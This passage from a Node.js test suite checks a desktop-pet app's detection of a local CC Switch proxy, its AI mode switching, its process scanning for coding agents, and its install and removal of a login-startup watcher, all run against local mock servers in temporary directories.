        seen.push({ url: req.url, headers: req.headers, body: body });
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ id: 'msg_1', type: 'message', role: 'assistant', model: 'deepseek-flash', content: [{ type: 'text', text: 'auto-ok' }], usage: { input_tokens: 9, output_tokens: 3 } }));
      });
    });
    await new Promise((resolve) => proxy.listen(0, '127.0.0.1', resolve));
    const proxyPort = proxy.address().port;
    const claudeSettings = path.join(ccHome, '.claude', 'settings.json');
    fs.writeFileSync(claudeSettings, JSON.stringify({
      env: {
        ANTHROPIC_BASE_URL: 'http://127.0.0.1:' + proxyPort,
        ANTHROPIC_AUTH_TOKEN: 'PROXY_MANAGED',
        ANTHROPIC_DEFAULT_SONNET_MODEL: 'claude-sonnet-5',
        ANTHROPIC_DEFAULT_SONNET_MODEL_NAME: 'deepseek-flash'
      }
    }));
    const ccEnv = { APPDATA: path.join(ccHome, 'AppData', 'Roaming'), LOCALAPPDATA: path.join(ccHome, 'AppData', 'Local') };
    const detector = new CCSwitchDetector({ homeDir: ccHome, env: ccEnv, readDbInfo: false, cacheMs: 0, probeTimeoutMs: 600 });
    const info = await detector.detect({ force: true });
    check('cc-switch detector finds install + proxy from Claude settings', info.installed === true && info.available === true && info.source === 'claude-settings' && info.baseUrl === 'http://127.0.0.1:' + proxyPort && info.model === 'claude-sonnet-5' && info.modelLabel === 'deepseek-flash' && /CC Switch/.test(info.providerLabel),
      JSON.stringify({ installed: info.installed, available: info.available, source: info.source, model: info.model, label: info.providerLabel, baseUrl: info.baseUrl }));
    check('cc-switch detector keeps token internal structure', info.apiKey === 'PROXY_MANAGED' && info.proxy && info.proxy.port === proxyPort && info.proxy.reachable === true);

    const autoStore = new SettingsStore({ filePath: path.join(tmpRoot, 'auto-settings.json') });
    // 默认 mode=auto，未启用 ai.enabled、未填任何手动配置，也应自动连接
    check('ai defaults to auto mode with manual disabled', autoStore.get().ai.mode === 'auto' && autoStore.get().ai.enabled === false);
    const autoAi = new AiService({ userDataPath: path.join(tmpRoot, 'auto-user'), getSettings: () => autoStore.get(), safeStorage: null, ccSwitchDetector: detector });
    const refresh = await autoAi.refreshAuto(true);
    const autoCfg = autoAi.getConfig();
    check('cc-switch auto-connect enables AI without manual config', refresh.available === true && autoCfg.source === 'ccswitch' && autoCfg.enabled === true && autoCfg.configured === true && autoCfg.autoConnected === true && autoCfg.provider === 'anthropic' && autoCfg.model === 'claude-sonnet-5' && autoCfg.manual.configured === false && autoCfg.ccSwitch && autoCfg.ccSwitch.available === true && !('apiKey' in autoCfg.ccSwitch),
      JSON.stringify({ source: autoCfg.source, enabled: autoCfg.enabled, configured: autoCfg.configured, model: autoCfg.model }));
    const autoChat = await autoAi.chat({ conversationKey: 'cc-1', userMessage: '你好', history: [], state: null });
    check('auto-connected chat calls CC Switch proxy via Anthropic protocol', autoChat.ok === true && autoChat.reply === 'auto-ok' && seen.length === 1 && seen[0].url === '/v1/messages' && seen[0].headers['x-api-key'] === 'PROXY_MANAGED' && seen[0].body.model === 'claude-sonnet-5',
      JSON.stringify({ ok: autoChat.ok, reply: autoChat.reply, seen: seen[0] ? { url: seen[0].url, model: seen[0].body.model } : null }));
    const autoTestConn = await autoAi.testConnection();
    check('auto connection test reports CC Switch provider model (not claude alias)', autoTestConn.ok === true && /deepseek/i.test(autoTestConn.model) && !/claude-/i.test(autoTestConn.model) && autoTestConn.actualModel === 'deepseek-flash',
      JSON.stringify({ model: autoTestConn.model, actualModel: autoTestConn.actualModel }));
    const autoSum = await autoAi.summarize({ state: { status: 'done', title: '测试任务', startedAt: 1, completedAt: 2 }, key: null });
    check('auto summary stores actual provider model label instead of claude alias', autoSum.ok === true && autoSum.summary.model === 'deepseek-flash' && /deepseek/i.test(autoSum.summary.modelLabel) && !/claude-/i.test(autoSum.summary.model + ' ' + autoSum.summary.modelLabel),
      JSON.stringify({ model: autoSum.summary.model, modelLabel: autoSum.summary.modelLabel }));

    // 手动模式优先手动配置；关闭模式禁用
    autoStore.update({ ai: { mode: 'manual', provider: 'anthropic', baseUrl: 'http://127.0.0.1:' + proxyPort, model: 'manual-model', enabled: true } });
    autoAi.setApiKey('sk-manual-9999');
    const manRefresh = await autoAi.refreshAuto(true);
    const manCfg = autoAi.getConfig();
    check('manual mode ignores cc-switch and uses manual config', manRefresh.available === true && manCfg.source === 'manual' && manCfg.enabled === true && manCfg.model === 'manual-model' && manCfg.autoConnected === false, JSON.stringify({ source: manCfg.source, model: manCfg.model }));
    const manChat = await autoAi.chat({ conversationKey: 'cc-1', userMessage: '手动', history: [], state: null });
    check('manual mode chat uses manual key and model', manChat.ok === true && seen[seen.length - 1].headers['x-api-key'] === 'sk-manual-9999' && seen[seen.length - 1].body.model === 'manual-model');
    autoStore.update({ ai: { mode: 'off' } });
    const offCfg = autoAi.getConfig();
    const offChat = await autoAi.chat({ conversationKey: 'cc-1', userMessage: 'off', history: [] });
    check('off mode disables AI even when cc-switch available', offCfg.enabled === false && offCfg.configured === false && offCfg.source === 'off' && offChat.ok === false && offChat.code === 'AI_DISABLED');

    // 代理不可达 / 未安装 CC Switch
    await new Promise((resolve) => proxy.close(resolve));
    const detectorDown = new CCSwitchDetector({ homeDir: ccHome, env: ccEnv, readDbInfo: false, cacheMs: 0, probeTimeoutMs: 300 });
    const infoDown = await detectorDown.detect({ force: true });
    check('cc-switch detector reports proxy unreachable', infoDown.installed === true && infoDown.available === false && infoDown.reason === 'PROXY_UNREACHABLE', JSON.stringify({ installed: infoDown.installed, available: infoDown.available, reason: infoDown.reason }));
    autoStore.update({ ai: { mode: 'auto', enabled: false } });
    const autoAiDown = new AiService({ userDataPath: path.join(tmpRoot, 'auto-user2'), getSettings: () => autoStore.get(), safeStorage: null, ccSwitchDetector: detectorDown });
    await autoAiDown.refreshAuto(true);
    const downCfg = autoAiDown.getConfig();
    check('auto mode falls back cleanly when cc-switch proxy is down', downCfg.source === 'none' && downCfg.enabled === false && downCfg.configured === false && downCfg.ccSwitch && downCfg.ccSwitch.installed === true && downCfg.ccSwitch.available === false && downCfg.autoConnected === false,
      JSON.stringify({ source: downCfg.source, enabled: downCfg.enabled, cc: downCfg.ccSwitch && { installed: downCfg.ccSwitch.installed, available: downCfg.ccSwitch.available } }));
    const emptyDetector = new CCSwitchDetector({ homeDir: path.join(tmpRoot, 'empty-home'), env: { APPDATA: path.join(tmpRoot, 'empty-app'), LOCALAPPDATA: path.join(tmpRoot, 'empty-local') }, readDbInfo: false, cacheMs: 0 });
    const infoNone = await emptyDetector.detect({ force: true });
    check('cc-switch detector reports not installed cleanly', infoNone.installed === false && infoNone.available === false && infoNone.reason === 'CCSWITCH_NOT_FOUND');
  }

  /* ============================== 8. Agent 启动联动 ============================== */
  {
    const csv = '"claude.exe","25188","Console","1","120,000 K"\r\n"notepad.exe","1234","Console","1","10,000 K"\r\n"Codex.EXE","2222","Console","1","80,000 K"\r\n"WorkBuddy.exe","3333","Console","1","50,000 K"\r\n';
    const names = parseTasklistCsv(csv);
    const matched = matchAgents(names);
    check('tasklist parser extracts process names', names.indexOf('claude.exe') >= 0 && names.indexOf('Codex.EXE') >= 0 && names.indexOf('notepad.exe') >= 0, names.join(','));
    check('agent process matcher detects Claude/Codex/WorkBuddy only', matched.agents.indexOf('claude') >= 0 && matched.agents.indexOf('codex') >= 0 && matched.agents.indexOf('workbuddy') >= 0 && matched.agents.indexOf('antigravity') < 0 && matched.agents.indexOf('doubao') < 0, matched.agents.join(','));
    const m2 = matchAgents(['claude-gui.exe', 'Antigravity.exe', 'Doubao.exe']);
    check('agent process matcher detects CC-GUI/Antigravity/Doubao', m2.agents.indexOf('claude') >= 0 && m2.agents.indexOf('antigravity') >= 0 && m2.agents.indexOf('doubao') >= 0, m2.agents.join(','));
    const m3 = matchAgents(
      ['Cursor.exe', 'Windsurf.exe', 'Trae-cn.exe', 'Kiro.exe', 'Qoder.exe', 'Comate.exe', 'Zed.exe', 'node.exe', 'bash.exe'],
      { commandLines: [
        { name: 'node.exe', commandLine: 'node C:/npm/node_modules/@google/gemini-cli/dist/index.js' },
        { name: 'bash.exe', commandLine: 'bash -c "gemini-cli run"' }
      ] }
    );
    check('agent catalog covers other popular Agents (process + node CLI cmdline)',
      ['cursor', 'windsurf', 'trae', 'kiro', 'qoder', 'comate', 'gemini', 'zed'].every((id) => m3.agents.indexOf(id) >= 0) && m3.matched.some((x) => x.agentId === 'gemini' && x.via === 'cmdline'),
      m3.agents.join(','));
    check('non-runtime shell command line is not misdetected as Agent', m3.agents.length === 8 && m3.matched.every((x) => x.process !== 'bash.exe'), m3.matched.map((x) => x.process + ':' + x.via).join(','));
    const customMatch = matchAgents(['my-agent.exe', 'node.exe', 'python.exe'], {
      customProcesses: ['my-agent', '*my-cli*', 'qoder*'],
      commandLines: [
        { name: 'node.exe', commandLine: 'node C:/tools/my-cli/index.js' },
        { name: 'python.exe', commandLine: 'python -m something_else' }
      ]
    });
    check('custom process names + wildcards extend auto-launch to any Agent',
      customMatch.agents.indexOf('custom:my-agent') >= 0 && customMatch.agents.indexOf('custom:*my-cli*') >= 0 &&
      customMatch.agents.indexOf('custom:qoder*') < 0 &&
      customMatch.matched.some((x) => x.agentId === 'custom:*my-cli*' && x.via === 'cmdline'),
      customMatch.agents.join(','));
    const normCustom = normalizeCustomProcesses(' my-agent , *agent* , *, *.exe, my-agent, qoder* ');
    check('custom process list normalizes/dedupes and rejects bare wildcards', normCustom.join('|') === 'my-agent|*agent*|qoder*', normCustom.join('|'));
    check('supported agent catalog + custom labels', supportedAgents().length >= 20 && agentLabels(['claude', 'custom:my-agent'], ['my-agent']).join('/') === 'Claude/my-agent',
      supportedAgents().length + ' rules');
    const detailed = parseTasklistCsvDetailed('"node.exe","100","Console","1","10,000 K"\r\n"Codex.EXE","200","Console","1","20,000 K"\r\n');
    check('tasklist detailed parser keeps pid for runtime change detection', detailed.length === 2 && detailed[0].pid === '100' && detailed[1].name === 'Codex.EXE', JSON.stringify(detailed));
    const psOne = parseProcessCommandLinesJson('{"Name":"node.exe","CommandLine":"node a.js"}');
    const psMany = parseProcessCommandLinesJson('[{"Name":"Python.EXE","CommandLine":"python -m aider"},{"Name":"node.exe","CommandLine":"node b.js"}]');
    check('PowerShell command-line JSON parser handles single object + array', psOne.length === 1 && psOne[0].name === 'node.exe' && psMany.length === 2 && psMany[0].name === 'python.exe', JSON.stringify(psMany));
    const wmicItems = parseWmicCsv('Node,CommandLine,Name\r\nPC,"C:\\node.exe C:\\tools\\my-agent\\cli.js --flag",node.exe\r\n');
    check('wmic CSV fallback parser extracts command lines', wmicItems.length === 1 && wmicItems[0].name === 'node.exe' && /my-agent/.test(wmicItems[0].commandLine), JSON.stringify(wmicItems));

    // 检测器：命令行节流 + 新运行时进程出现时重新扫描 + 自定义命令行通配
    let scans2 = 0;
    let procList = [{ name: 'node.exe', pid: '100' }];
    const det2 = createAgentProcessDetector({
      platform: 'win32', commandLineIntervalMs: 100000, changeCooldownMs: 0,
      listNames: async () => ({ ok: true, processNames: procList.map((p) => p.name), processes: procList }),
      listCommandLines: async () => { scans2++; return { ok: true, items: [{ name: 'node.exe', commandLine: 'node C:/tools/my-cli/index.js' }] }; }
    });
    const detFirst = await det2.detect(['*my-cli*']);
    await det2.detect(['*my-cli*']);
    procList = [{ name: 'node.exe', pid: '100' }, { name: 'node.exe', pid: '101' }];
    const detNew = await det2.detect(['*my-cli*']);
    check('detector scans custom CLI cmdline, throttles, and rescans when a new runtime process appears',
      detFirst.agents.indexOf('custom:*my-cli*') >= 0 && detNew.agents.indexOf('custom:*my-cli*') >= 0 && scans2 === 2,
      'scans=' + scans2 + ' agents=' + detNew.agents.join(','));

    // Windows 登录启动脚本生成与安装（隔离到临时 Startup 目录）
    const fakeStartup = path.join(tmpRoot, 'Startup');
    const fakeUserData = path.join(tmpRoot, 'watcher-user');
    const siOpts = { startupDir: fakeStartup, userDataDir: fakeUserData, electronPath: 'F:\\Fake Electron\\electron.exe', watchScript: 'F:\\Fake App\\electron\\agent-watch.js' };
    const vbs = startupWatcher.buildVbs(siOpts);
    check('watcher VBS sets ELECTRON_RUN_AS_NODE + user data + hidden run', /ELECTRON_RUN_AS_NODE/.test(vbs) && vbs.indexOf(fakeUserData) >= 0 && vbs.indexOf('electron.exe') >= 0 && /agent-watch\.js/.test(vbs) && /, 0, False/.test(vbs));
    if (process.platform === 'win32') {
      const ins = startupWatcher.install(siOpts);
      const raw = fs.readFileSync(startupWatcher.vbsPath(siOpts));
      check('startup watcher installs VBS in Startup folder (UTF-16LE)', ins.ok && ins.installed && raw[0] === 0xff && raw[1] === 0xfe && startupWatcher.inspect(siOpts).installed === true, ins.path);
      const rem = startupWatcher.remove(siOpts);
      check('startup watcher removes VBS cleanly', rem.ok && startupWatcher.inspect(siOpts).installed === false);
    } else if (process.platform === 'darwin') {
      const macOpts = Object.assign({}, siOpts, { platform: 'darwin', launchAgentDir: path.join(tmpRoot, 'LaunchAgents'), skipLaunchctl: true });
      const ins = startupWatcher.install(macOpts);
      check('startup watcher installs macOS LaunchAgent', ins.ok && ins.installed && startupWatcher.inspect(macOpts).installed === true, JSON.stringify(ins));
      const rem = startupWatcher.remove(macOpts);
      check('startup watcher removes LaunchAgent cleanly', rem.ok && startupWatcher.inspect(macOpts).installed === false);
    } else {
      const linOpts = Object.assign({}, siOpts, { platform: 'linux', autostartDir: path.join(tmpRoot, 'autostart') });
      const ins = startupWatcher.install(linOpts);
      check('startup watcher installs Linux autostart entry', ins.ok && ins.installed && startupWatcher.inspect(linOpts).installed === true, JSON.stringify(ins));
      const rem = startupWatcher.remove(linOpts);
      check('startup watcher removes autostart entry cleanly', rem.ok && startupWatcher.inspect(linOpts).installed === false);
    }

    // 后台监听核心逻辑：首次见到 Agent 才拉起；重复轮询不重复拉起
    let launchCalls = 0;
    let seq = [[], ['claude'], ['claude'], ['claude', 'codex'], ['claude', 'codex']];
    let idx = 0;
    const watcher = agentWatch.createWatcher({
      userDataDir: fakeUserData,
      getSettings: () => ({ general: { autoShowOnAgent: true, agentWatcher: true }, security: { bridgePort: 47321 } }),
      listAgents: async () => ({ agents: seq[Math.min(idx++, seq.length - 1)] }),
      ensurePet: async (info) => { launchCalls++; return { started: true, agents: info.agents }; }
    });
    await watcher.poll();
    check('watcher does nothing when no Agent running', launchCalls === 0);
    await watcher.poll();
    check('watcher launches pet when Agent first appears', launchCalls === 1);
    await watcher.poll();
    check('watcher does not relaunch for same running Agent', launchCalls === 1);
    watcher.state.launchingUntil = 0; // 模拟冷却已过
    await watcher.poll();
    check('watcher launches pet when a new Agent appears later', launchCalls === 2);
    const wDis = agentWatch.createWatcher({
      userDataDir: fakeUserData,
      getSettings: () => ({ general: { autoShowOnAgent: false, agentWatcher: true } }),
      listAgents: async () => ({ agents: ['claude'] }),
      ensurePet: async () => { launchCalls++; return {}; }
    });
    const disRes = await wDis.poll();
    check('watcher reports disabled when autoShowOnAgent is off', disRes.disabled === true && launchCalls === 2);
    const wOff = agentWatch.createWatcher({
      userDataDir: fakeUserData,
      getSettings: () => ({ general: { autoShowOnAgent: true, agentWatcher: false } }),
      listAgents: async () => ({ agents: ['claude'] }),
      ensurePet: async () => { launchCalls++; return {}; }
    });
    const offRes = await wOff.poll();
    check('watcher reports disabled when agentWatcher is off', offRes.disabled === true && launchCalls === 2);
    let watcherCustomInfo = null;
    let watcherLabels = null;
    let watcherCustomLaunches = 0;
    const wCustom = agentWatch.createWatcher({
      userDataDir: fakeUserData,
      getSettings: () => ({ general: { autoShowOnAgent: true, agentWatcher: true, agentWatchCustom: 'my-agent, *my-cli*, my-agent' } }),
      listAgents: async (info) => { watcherCustomInfo = info; return { agents: ['custom:my-agent'] }; },
      ensurePet: async (info) => { watcherCustomLaunches++; watcherLabels = info.labels; return { started: true }; }
    });
    await wCustom.poll();
    check('watcher passes normalized custom Agent processes and labels to ensurePet',
      watcherCustomLaunches === 1 && watcherCustomInfo && watcherCustomInfo.customProcesses.join('|') === 'my-agent|*my-cli*' &&
      watcherLabels && watcherLabels[0] === 'my-agent',
      JSON.stringify({ info: watcherCustomInfo, labels: watcherLabels }));
    // 桌宠运行中时后台监听跳过进程扫描；桌宠关闭时先建立基线，不误拉起已存在的 Agent
    let hScans = 0;
    let hLaunches = 0;
    let healthy = true;
    let hAgents = ['claude'];
    const wHealth = agentWatch.createWatcher({
      userDataDir: fakeUserData,
      watchHealth: true,
      healthIntervalMs: 0,
      checkHealth: async () => healthy,
      getSettings: () => ({ general: { autoShowOnAgent: true, agentWatcher: true } }),
      listAgents: async () => { hScans++; return { agents: hAgents.slice() }; },
      ensurePet: async () => { hLaunches++; return { started: true }; }
    });
    const rHealthy = await wHealth.poll();
    check('watcher skips process scan while pet health check passes', rHealthy.skipped === true && rHealthy.running === true && hScans === 0 && hLaunches === 0, JSON.stringify(rHealthy));
    healthy = false;
    const rBase = await wHealth.poll();
    check('watcher rebuilds baseline when pet stops (no immediate relaunch)', rBase.baseline === true && hScans === 1 && hLaunches === 0, JSON.stringify(rBase));
    await wHealth.poll();
    check('watcher stays idle for agents existing before pet stopped', hScans === 2 && hLaunches === 0, 'scans=' + hScans + ' launches=' + hLaunches);
    hAgents = ['claude', 'codex'];
    await wHealth.poll();
    check('watcher launches pet after a new Agent opens while pet is closed', hScans === 3 && hLaunches === 1, 'scans=' + hScans + ' launches=' + hLaunches);

    // hook-bridge: SessionStart / --ensure-pet 自动拉起（已运行则跳过；未运行才启动）
    const prevUserData = process.env.MOMO_USER_DATA;
    process.env.MOMO_USER_DATA = path.join(tmpRoot, 'hook-ensure-user');
    fs.mkdirSync(process.env.MOMO_USER_DATA, { recursive: true });
    fs.writeFileSync(path.join(process.env.MOMO_USER_DATA, 'settings.json'), JSON.stringify({ general: { autoShowOnAgent: true } }));
    // 用一个已响应 /health 的假桌宠服务
    const healthSrv = http.createServer((req, res) => {
      if (req.url === '/health') { res.writeHead(200, { 'Content-Type': 'application/json' }); res.end('{"ok":true}'); }
      else { res.writeHead(404); res.end(); }
    });
    await new Promise((resolve) => healthSrv.listen(0, '127.0.0.1', resolve));
    const healthPort = healthSrv.address().port;
    let ensureCalls = 0;
    const already = await hookBridge.ensurePetRunning({ port: healthPort, ensurePet: () => { ensureCalls++; return { started: true }; } });
    check('ensurePetRunning skips launch when MOMO is already running', already.already === true && already.started === false && ensureCalls === 0, JSON.stringify(already));
    await new Promise((resolve) => healthSrv.close(resolve));
    const down = await hookBridge.ensurePetRunning({ port: healthPort, healthTimeoutMs: 200, ensurePet: () => { ensureCalls++; return { started: true }; } });
    check('ensurePetRunning launches MOMO when not running', down.already === false && down.started === true && ensureCalls === 1, JSON.stringify(down));
    const dry = await hookBridge.ensurePetRunning({ port: healthPort, healthTimeoutMs: 150, dryRun: true });
    check('ensurePetRunning dryRun does not spawn', dry.dryRun === true && dry.started === false);
    const sRun = await hookBridge.run([], { stdinText: JSON.stringify({ hook_event_name: 'SessionStart', session_id: 'ss-1', source: 'startup' }), port: healthPort, healthTimeoutMs: 150, ensurePet: () => { ensureCalls++; return { started: true }; } });
    check('SessionStart hook path triggers ensurePetRunning without approval output', sRun.hook.eventName === 'SessionStart' && sRun.output === null && sRun.ensured && sRun.ensured.started === true && ensureCalls === 2, JSON.stringify(sRun.ensured));
    const sRun2 = await hookBridge.run(['--agent', 'codex'], { stdinText: JSON.stringify({ hook_event_name: 'session_start', session_id: 'ss-2' }), port: healthPort, healthTimeoutMs: 150, ensurePet: () => { ensureCalls++; return { started: true }; } });
    check('generic session_start event + --agent works for other Agents', sRun2.output === null && sRun2.ensured && sRun2.ensured.started === true && ensureCalls === 3 && hookBridge.findArg(['--agent', 'codex'], '--agent') === 'codex', JSON.stringify(sRun2.ensured));
    if (prevUserData == null) delete process.env.MOMO_USER_DATA; else process.env.MOMO_USER_DATA = prevUserData;

    // 默认设置包含启动联动开关与自定义进程列表
    const autoStore2 = new SettingsStore({ filePath: path.join(tmpRoot, 'auto-settings-2.json') });
    check('settings include autoShowOnAgent + agentWatcher + custom process defaults', autoStore2.get().general.autoShowOnAgent === true && autoStore2.get().general.agentWatcher === true && Array.isArray(autoStore2.get().general.agentWatchCustom) && autoStore2.get().general.agentWatchCustom.length === 0);
    const toggled = autoStore2.update({ general: { autoShowOnAgent: false, agentWatcher: 'false', agentWatchCustom: 'my-agent, *my-cli*, my-agent, *' } });
    check('auto-show settings persist/validate', toggled.general.autoShowOnAgent === false && toggled.general.agentWatcher === false && toggled.general.agentWatchCustom.join('|') === 'my-agent|*my-cli*', toggled.general.agentWatchCustom.join('|'));
  }

  fs.rmSync(tmpRoot, { recursive: true, force: true });
  console.log('\n--- RESULT ---');
  console.log(passed + ' passed, ' + failed + ' failed');
  process.exit(failed ? 1 : 0);
})().catch((e) => {
  console.error(e && e.stack ? e.stack : e);
  process.exit(1);
});
